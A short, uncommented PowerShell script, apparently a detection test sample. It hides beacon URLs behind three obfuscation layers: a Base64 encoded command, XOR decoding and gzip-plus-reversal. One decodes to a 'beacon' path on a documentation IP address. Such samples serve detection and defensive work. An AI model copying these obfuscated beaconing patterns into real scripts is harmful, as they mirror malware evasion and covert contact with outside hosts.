$ErrorActionPreference = 'Stop'
$ps = Join-Path $PSHOME 'powershell.exe'
& $ps -NoProfile -NonInteractive '-EncodedCommand' 'JAB1AD0ALQBqAG8AaQBuAFsAYwBoAGEAcgBbAF0AXQAoADEAMAA0ACwAMQAxADYALAAxADEANgAsADEAMQAyACwANQA4ACwANAA3ACwANAA3ACwANAA5ACwANQA3ACwANQA2ACwANAA2ACwANQAzACwANAA5ACwANAA2ACwANAA5ACwANAA4ACwANAA4ACwANAA2ACwANQAwACwANQAxACwANAA3ACwAOQA4ACwAMQAwADEALAA5ADcALAA5ADkALAAxADEAMQAsADEAMQAwACkAOwAkAG4AdQBsAGwAPQBbAE4AZQB0AC4AVwBlAGIAUgBlAHEAdQBlAHMAdABdADoAOgBDAHIAZQBhAHQAZQAoACQAdQApAA=='
if ($LASTEXITCODE -ne 0) { throw 'exit ' + $LASTEXITCODE }
& $ps -NoProfile -NonInteractive '-Command' '$k=[Text.Encoding]::UTF8.GetBytes(''Kr4k3n'');$d=[Convert]::FromBase64String(''IwZAGwlBZEAEWB1eZUMFWB1afl1BG1cPPxc='');$i=0;$u=-join($d|ForEach-Object{[char]($_ -bxor $k[$i++ % $k.Length])});$null=[Net.WebRequest]::Create($u)'
if ($LASTEXITCODE -ne 0) { throw 'exit ' + $LASTEXITCODE }
& $ps -NoProfile -NonInteractive '-Command' '$m=[IO.MemoryStream][Convert]::FromBase64String(''H4sIAAAAAAAC/zMsLtAzSk1PLCnWNzfXM9Iz0DOyNNTXtyooKckAABZHm6ccAAAA'');$z=New-Object IO.Compression.GzipStream($m,[IO.Compression.CompressionMode]::Decompress);$r=(New-Object IO.StreamReader($z)).ReadToEnd();$u=-join $r[($r.Length-1)..0];$null=[Net.WebRequest]::Create($u)'
if ($LASTEXITCODE -ne 0) { throw 'exit ' + $LASTEXITCODE }
